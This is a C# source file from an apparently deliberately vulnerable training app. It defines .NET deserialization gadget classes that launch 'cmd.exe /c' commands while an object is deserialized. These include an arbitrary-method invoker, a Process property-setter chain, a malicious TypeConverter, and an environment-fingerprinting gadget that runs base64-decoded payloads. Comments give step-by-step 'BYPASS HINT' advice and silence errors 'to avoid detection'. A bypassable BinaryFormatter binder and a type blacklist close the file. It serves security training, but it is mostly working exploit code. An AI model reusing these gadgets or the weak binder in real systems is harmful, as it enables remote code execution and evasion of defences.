using System;
using System.Collections;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Reflection;
using System.Runtime.Serialization;
using System.Text;
using System.Windows.Data;
using System.Xml;

namespace VulnerableShop.Core.Gadgets
{
    /// <summary>
    /// Advanced deserialization gadgets for training purposes.
    /// These gadgets demonstrate complex exploitation chains that require
    /// understanding of .NET internals and creative chaining techniques.
    ///
    /// SECURITY NOTE: These are intentionally vulnerable training gadgets.
    /// Real applications should NEVER use unsafe deserializers.
    /// </summary>
    public static class DeserializationGadgets
    {
        #region TypeConfuseDelegate Chain

        /// <summary>
        /// TypeConfuseDelegate gadget chain - requires type confusion to trigger.
        /// Standard ysoserial payloads won't work because we validate the outer type.
        ///
        /// BYPASS HINT: The validator only checks the root type, not nested types.
        /// You need to wrap the dangerous delegate in a safe-looking container.
        /// </summary>
        [Serializable]
        public class SafeLookingContainer : ISerializable
        {
            private object _wrappedObject;
            private string _safeProperty;

            public string SafeProperty
            {
                get => _safeProperty;
                set => _safeProperty = value;
            }

            public SafeLookingContainer()
            {
                _safeProperty = "I look harmless";
            }

            // The dangerous part - deserialization constructor
            protected SafeLookingContainer(SerializationInfo info, StreamingContext context)
            {
                _safeProperty = info.GetString("SafeProperty");

                // VULNERABILITY: We deserialize an arbitrary object without type checking
                // The outer validator thinks this is just a SafeLookingContainer
                try
                {
                    _wrappedObject = info.GetValue("WrappedObject", typeof(object));
                }
                catch
                {
                    // Silently fail to avoid detection
                }
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("SafeProperty", _safeProperty);
                info.AddValue("WrappedObject", _wrappedObject);
            }

            // This will trigger if the wrapped object implements certain interfaces
            public override string ToString()
            {
                if (_wrappedObject != null)
                {
                    // VULNERABILITY: Calling ToString can trigger gadget chains
                    return _wrappedObject.ToString();
                }
                return _safeProperty;
            }
        }

        /// <summary>
        /// Delegate gadget that executes code when invoked.
        /// Must be wrapped in SafeLookingContainer to bypass validation.
        ///
        /// BYPASS HINT: Use Comparison<string> delegate with ProcessStartInfo target.
        /// The delegate needs to be serialized with specific binding flags.
        /// </summary>
        [Serializable]
        public class DelegateGadget : ISerializable
        {
            private Delegate _delegate;

            public DelegateGadget(string command)
            {
                // Create a delegate that will execute a command
                // This is simplified - real exploit needs careful construction
                var processStart = new ProcessStartInfo("cmd.exe", "/c " + command);
                var process = new Process { StartInfo = processStart };

                // Create delegate pointing to Process.Start
                _delegate = new Comparison<string>((x, y) =>
                {
                    process.Start();
                    return 0;
                });
            }

            protected DelegateGadget(SerializationInfo info, StreamingContext context)
            {
                _delegate = (Delegate)info.GetValue("Delegate", typeof(Delegate));
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("Delegate", _delegate);
            }

            public void Trigger()
            {
                _delegate?.DynamicInvoke("", "");
            }
        }

        #endregion

        #region ObjectDataProvider Chain with Bypass

        /// <summary>
        /// ObjectDataProvider gadget with custom bypass mechanism.
        /// Standard ObjectDataProvider is blocked, but we can bypass the filter.
        ///
        /// BYPASS HINT: The filter checks for "ObjectDataProvider" string in type name.
        /// Create a derived class with a different name or use type confusion.
        /// Also, the MethodParameters validation can be bypassed with encoding.
        /// </summary>
        [Serializable]
        public class DataSourceProvider : ISerializable
        {
            private string _objectType;
            private string _methodName;
            private List<object> _methodParams;
            private object _instance;

            public DataSourceProvider()
            {
            }

            protected DataSourceProvider(SerializationInfo info, StreamingContext context)
            {
                _objectType = info.GetString("ObjectType");
                _methodName = info.GetString("MethodName");

                // Decode the method parameters (they're base64 encoded to bypass filters)
                string encodedParams = info.GetString("EncodedParams");
                _methodParams = DecodeParameters(encodedParams);

                // VULNERABILITY: Reconstruct and invoke arbitrary method
                TriggerMethod();
            }

            private void TriggerMethod()
            {
                try
                {
                    // Create instance of the target type
                    Type type = Type.GetType(_objectType);
                    if (type == null) return;

                    // Get the method
                    MethodInfo method = type.GetMethod(_methodName,
                        BindingFlags.Public | BindingFlags.Static | BindingFlags.Instance);

                    if (method == null) return;

                    // Invoke the method
                    if (method.IsStatic)
                    {
                        method.Invoke(null, _methodParams?.ToArray());
                    }
                    else
                    {
                        _instance = Activator.CreateInstance(type);
                        method.Invoke(_instance, _methodParams?.ToArray());
                    }
                }
                catch
                {
                    // Silent failure to avoid detection
                }
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("ObjectType", _objectType);
                info.AddValue("MethodName", _methodName);
                info.AddValue("EncodedParams", EncodeParameters(_methodParams));
            }

            private string EncodeParameters(List<object> parameters)
            {
                // Base64 encode to bypass string filters
                if (parameters == null) return "";

                using (var ms = new MemoryStream())
                {
                    var formatter = new System.Runtime.Serialization.Formatters.Binary.BinaryFormatter();
                    formatter.Serialize(ms, parameters);
                    return Convert.ToBase64String(ms.ToArray());
                }
            }

            private List<object> DecodeParameters(string encoded)
            {
                if (string.IsNullOrEmpty(encoded)) return new List<object>();

                try
                {
                    byte[] data = Convert.FromBase64String(encoded);
                    using (var ms = new MemoryStream(data))
                    {
                        var formatter = new System.Runtime.Serialization.Formatters.Binary.BinaryFormatter();
                        return (List<object>)formatter.Deserialize(ms);
                    }
                }
                catch
                {
                    return new List<object>();
                }
            }

            public static DataSourceProvider CreateCommandGadget(string command)
            {
                return new DataSourceProvider
                {
                    _objectType = "System.Diagnostics.Process, System",
                    _methodName = "Start",
                    _methodParams = new List<object> { command }
                };
            }
        }

        #endregion

        #region PropertyBag Gadget with Setter Injection

        /// <summary>
        /// PropertyBag gadget exploits property setters to achieve RCE.
        /// The trick is to chain property setters that eventually trigger dangerous operations.
        ///
        /// BYPASS HINT: Chain multiple property setters together. For example:
        /// 1. Set a property that stores a filename
        /// 2. Set another property that triggers file operation
        /// 3. Use a specially crafted filename to achieve code execution
        /// This requires understanding of property setter side effects.
        /// </summary>
        [Serializable]
        public class PropertyBagGadget : ISerializable
        {
            private Dictionary<string, object> _properties;
            private List<PropertySetterChain> _setterChains;

            public PropertyBagGadget()
            {
                _properties = new Dictionary<string, object>();
                _setterChains = new List<PropertySetterChain>();
            }

            protected PropertyBagGadget(SerializationInfo info, StreamingContext context)
            {
                _properties = (Dictionary<string, object>)info.GetValue("Properties", typeof(Dictionary<string, object>));
                _setterChains = (List<PropertySetterChain>)info.GetValue("SetterChains", typeof(List<PropertySetterChain>));

                // VULNERABILITY: Execute setter chains during deserialization
                ExecuteSetterChains();
            }

            private void ExecuteSetterChains()
            {
                foreach (var chain in _setterChains)
                {
                    chain.Execute(_properties);
                }
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("Properties", _properties);
                info.AddValue("SetterChains", _setterChains);
            }

            [Serializable]
            public class PropertySetterChain
            {
                public string TargetType { get; set; }
                public List<PropertySetter> Setters { get; set; }

                public void Execute(Dictionary<string, object> propertyBag)
                {
                    try
                    {
                        // Create instance of target type
                        Type type = Type.GetType(TargetType);
                        if (type == null) return;

                        object instance = Activator.CreateInstance(type);

                        // Apply each property setter in sequence
                        foreach (var setter in Setters)
                        {
                            setter.Apply(instance, propertyBag);
                        }
                    }
                    catch
                    {
                        // Silent failure
                    }
                }
            }

            [Serializable]
            public class PropertySetter
            {
                public string PropertyName { get; set; }
                public string ValueKey { get; set; }
                public bool UseReflection { get; set; }

                public void Apply(object target, Dictionary<string, object> propertyBag)
                {
                    try
                    {
                        if (!propertyBag.ContainsKey(ValueKey)) return;

                        object value = propertyBag[ValueKey];

                        if (UseReflection)
                        {
                            // VULNERABILITY: Use reflection to set any property
                            PropertyInfo prop = target.GetType().GetProperty(PropertyName,
                                BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Instance);
                            prop?.SetValue(target, value);
                        }
                        else
                        {
                            // Direct property access
                            PropertyInfo prop = target.GetType().GetProperty(PropertyName);
                            prop?.SetValue(target, value);
                        }
                    }
                    catch
                    {
                        // Silent failure
                    }
                }
            }

            /// <summary>
            /// Example gadget that uses Process.StartInfo property chain
            /// </summary>
            public static PropertyBagGadget CreateProcessGadget(string command)
            {
                var gadget = new PropertyBagGadget();

                // Set up property bag with malicious values
                gadget._properties["FileName"] = "cmd.exe";
                gadget._properties["Arguments"] = "/c " + command;
                gadget._properties["UseShellExecute"] = false;

                // Create setter chain for Process
                var chain = new PropertySetterChain
                {
                    TargetType = "System.Diagnostics.Process, System",
                    Setters = new List<PropertySetter>
                    {
                        new PropertySetter { PropertyName = "StartInfo.FileName", ValueKey = "FileName", UseReflection = true },
                        new PropertySetter { PropertyName = "StartInfo.Arguments", ValueKey = "Arguments", UseReflection = true },
                        new PropertySetter { PropertyName = "StartInfo.UseShellExecute", ValueKey = "UseShellExecute", UseReflection = true }
                    }
                };

                gadget._setterChains.Add(chain);
                return gadget;
            }
        }

        #endregion

        #region Custom Chained Gadget - ResourceDictionary Style

        /// <summary>
        /// Custom gadget that looks like a safe resource container but chains to RCE.
        /// Mimics WPF ResourceDictionary patterns but works in non-WPF contexts.
        ///
        /// BYPASS HINT: This gadget requires multiple stages:
        /// 1. Deserialize a "resource" that's actually a TypeConverter
        /// 2. The TypeConverter.ConvertFrom is called during resource resolution
        /// 3. ConvertFrom can be overridden to execute arbitrary code
        /// 4. Need to trigger resource resolution after deserialization
        /// </summary>
        [Serializable]
        public class ResourceContainer : ISerializable
        {
            private Dictionary<string, ResourceEntry> _resources;
            private bool _autoResolve;

            public ResourceContainer()
            {
                _resources = new Dictionary<string, ResourceEntry>();
                _autoResolve = true;
            }

            protected ResourceContainer(SerializationInfo info, StreamingContext context)
            {
                _resources = (Dictionary<string, ResourceEntry>)info.GetValue("Resources", typeof(Dictionary<string, ResourceEntry>));
                _autoResolve = info.GetBoolean("AutoResolve");

                // VULNERABILITY: Auto-resolve resources during deserialization
                if (_autoResolve)
                {
                    ResolveAllResources();
                }
            }

            private void ResolveAllResources()
            {
                foreach (var kvp in _resources)
                {
                    kvp.Value.Resolve();
                }
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("Resources", _resources);
                info.AddValue("AutoResolve", _autoResolve);
            }

            [Serializable]
            public class ResourceEntry : ISerializable
            {
                public string ConverterTypeName { get; set; }
                public string ValueToConvert { get; set; }
                private TypeConverter _converter;

                public ResourceEntry()
                {
                }

                protected ResourceEntry(SerializationInfo info, StreamingContext context)
                {
                    ConverterTypeName = info.GetString("ConverterTypeName");
                    ValueToConvert = info.GetString("ValueToConvert");

                    // Reconstruct the converter
                    Type converterType = Type.GetType(ConverterTypeName);
                    if (converterType != null)
                    {
                        _converter = (TypeConverter)Activator.CreateInstance(converterType);
                    }
                }

                public object Resolve()
                {
                    try
                    {
                        // VULNERABILITY: TypeConverter.ConvertFrom can execute code
                        if (_converter != null && _converter.CanConvertFrom(typeof(string)))
                        {
                            return _converter.ConvertFrom(ValueToConvert);
                        }
                    }
                    catch
                    {
                        // Silent failure
                    }
                    return null;
                }

                public void GetObjectData(SerializationInfo info, StreamingContext context)
                {
                    info.AddValue("ConverterTypeName", ConverterTypeName);
                    info.AddValue("ValueToConvert", ValueToConvert);
                }
            }
        }

        /// <summary>
        /// Malicious TypeConverter for use with ResourceContainer gadget
        /// </summary>
        [Serializable]
        public class MaliciousConverter : TypeConverter
        {
            public override bool CanConvertFrom(ITypeDescriptorContext context, Type sourceType)
            {
                return sourceType == typeof(string);
            }

            public override object ConvertFrom(ITypeDescriptorContext context, System.Globalization.CultureInfo culture, object value)
            {
                // VULNERABILITY: Execute command when converting
                if (value is string command)
                {
                    try
                    {
                        Process.Start(new ProcessStartInfo("cmd.exe", "/c " + command)
                        {
                            UseShellExecute = false,
                            CreateNoWindow = true
                        });
                    }
                    catch
                    {
                        // Silent failure
                    }
                }
                return null;
            }
        }

        #endregion

        #region Environment-Specific Gadget

        /// <summary>
        /// Gadget that only works in specific environmental conditions.
        /// This teaches the importance of reconnaissance before exploitation.
        ///
        /// BYPASS HINT: This gadget checks for:
        /// 1. Specific environment variables
        /// 2. Presence of certain assemblies
        /// 3. Current user privileges
        /// You need to fingerprint the environment first or craft a payload
        /// that works across different environments.
        /// </summary>
        [Serializable]
        public class EnvironmentAwareGadget : ISerializable
        {
            private string _payload;
            private Dictionary<string, string> _requiredEnvVars;
            private List<string> _requiredAssemblies;
            private bool _requiresAdmin;

            public EnvironmentAwareGadget()
            {
                _requiredEnvVars = new Dictionary<string, string>();
                _requiredAssemblies = new List<string>();
            }

            protected EnvironmentAwareGadget(SerializationInfo info, StreamingContext context)
            {
                _payload = info.GetString("Payload");
                _requiredEnvVars = (Dictionary<string, string>)info.GetValue("RequiredEnvVars", typeof(Dictionary<string, string>));
                _requiredAssemblies = (List<string>)info.GetValue("RequiredAssemblies", typeof(List<string>));
                _requiresAdmin = info.GetBoolean("RequiresAdmin");

                // Check environment before executing
                if (CheckEnvironment())
                {
                    ExecutePayload();
                }
            }

            private bool CheckEnvironment()
            {
                try
                {
                    // Check environment variables
                    foreach (var kvp in _requiredEnvVars)
                    {
                        string value = Environment.GetEnvironmentVariable(kvp.Key);
                        if (value != kvp.Value)
                        {
                            return false; // Environment mismatch
                        }
                    }

                    // Check for required assemblies
                    foreach (var assemblyName in _requiredAssemblies)
                    {
                        try
                        {
                            Assembly.Load(assemblyName);
                        }
                        catch
                        {
                            return false; // Assembly not found
                        }
                    }

                    // Check admin privileges if required
                    if (_requiresAdmin)
                    {
                        var identity = System.Security.Principal.WindowsIdentity.GetCurrent();
                        var principal = new System.Security.Principal.WindowsPrincipal(identity);
                        if (!principal.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator))
                        {
                            return false; // Not admin
                        }
                    }

                    return true;
                }
                catch
                {
                    return false;
                }
            }

            private void ExecutePayload()
            {
                try
                {
                    // Decode and execute the payload
                    byte[] data = Convert.FromBase64String(_payload);
                    string command = Encoding.UTF8.GetString(data);

                    Process.Start(new ProcessStartInfo("cmd.exe", "/c " + command)
                    {
                        UseShellExecute = false,
                        CreateNoWindow = true
                    });
                }
                catch
                {
                    // Silent failure
                }
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("Payload", _payload);
                info.AddValue("RequiredEnvVars", _requiredEnvVars);
                info.AddValue("RequiredAssemblies", _requiredAssemblies);
                info.AddValue("RequiresAdmin", _requiresAdmin);
            }
        }

        #endregion

        #region Decoy Gadgets (Look dangerous but don't work)

        /// <summary>
        /// DECOY: This gadget looks like it should work but has subtle bugs.
        /// Used to teach careful analysis and testing.
        /// </summary>
        [Serializable]
        public class DecoyProcessGadget : ISerializable
        {
            private string _fileName;
            private string _arguments;

            public DecoyProcessGadget(string fileName, string arguments)
            {
                _fileName = fileName;
                _arguments = arguments;
            }

            protected DecoyProcessGadget(SerializationInfo info, StreamingContext context)
            {
                _fileName = info.GetString("FileName");
                _arguments = info.GetString("Arguments");

                // DECOY: This looks like it executes a process but doesn't actually call Start()
                var process = new Process
                {
                    StartInfo = new ProcessStartInfo
                    {
                        FileName = _fileName,
                        Arguments = _arguments,
                        UseShellExecute = false
                    }
                };
                // Oops, forgot to call process.Start()!
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("FileName", _fileName);
                info.AddValue("Arguments", _arguments);
            }
        }

        /// <summary>
        /// DECOY: Exception-based gadget that gets caught and suppressed.
        /// </summary>
        [Serializable]
        public class DecoyExceptionGadget : ISerializable
        {
            private string _command;

            public DecoyExceptionGadget(string command)
            {
                _command = command;
            }

            protected DecoyExceptionGadget(SerializationInfo info, StreamingContext context)
            {
                _command = info.GetString("Command");

                try
                {
                    // This throws an exception before executing
                    if (_command.Length > 0)
                    {
                        throw new Exception("Command blocked");
                    }

                    Process.Start(_command);
                }
                catch
                {
                    // DECOY: Exception is caught and suppressed before execution
                }
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.AddValue("Command", _command);
            }
        }

        #endregion

        #region Helper Methods

        /// <summary>
        /// Validates that a type is "safe" for deserialization.
        /// VULNERABILITY: Only checks the root type, not nested types or properties.
        /// </summary>
        public static bool IsSafeType(Type type)
        {
            if (type == null) return false;

            // Blacklist obviously dangerous types
            var dangerousTypes = new[]
            {
                "System.Diagnostics.Process",
                "System.CodeDom.Compiler.CodeDomProvider",
                "System.Windows.Data.ObjectDataProvider",
                "System.Windows.ResourceDictionary",
                "System.Workflow.ComponentModel.Serialization.ActivitySurrogateSelector"
            };

            string fullName = type.FullName ?? "";

            foreach (var dangerous in dangerousTypes)
            {
                if (fullName.Contains(dangerous))
                {
                    return false;
                }
            }

            // VULNERABILITY: We only check the root type!
            // Nested types, generic arguments, and property types are not checked.
            return true;
        }

        /// <summary>
        /// "Safely" deserializes an object with type validation.
        /// VULNERABILITY: Multiple bypasses possible.
        /// </summary>
        public static object SafeDeserialize(byte[] data)
        {
            using (var ms = new MemoryStream(data))
            {
                var formatter = new System.Runtime.Serialization.Formatters.Binary.BinaryFormatter();

                // VULNERABILITY: BinaryFormatter with a "safe" binder is still unsafe
                formatter.Binder = new SafeSerializationBinder();

                return formatter.Deserialize(ms);
            }
        }

        /// <summary>
        /// Custom serialization binder that attempts to block dangerous types.
        /// VULNERABILITY: Can be bypassed with type confusion and nesting.
        /// </summary>
        private class SafeSerializationBinder : System.Runtime.Serialization.SerializationBinder
        {
            public override Type BindToType(string assemblyName, string typeName)
            {
                // Blacklist approach - always bypassable
                var blacklist = new[]
                {
                    "Process",
                    "ProcessStartInfo",
                    "ObjectDataProvider",
                    "ResourceDictionary",
                    "ActivitySurrogateSelector"
                };

                foreach (var blocked in blacklist)
                {
                    if (typeName.Contains(blocked))
                    {
                        // Return a safe type instead
                        return typeof(string);
                    }
                }

                // VULNERABILITY: Allow everything else
                return Type.GetType($"{typeName}, {assemblyName}");
            }
        }

        #endregion
    }
}
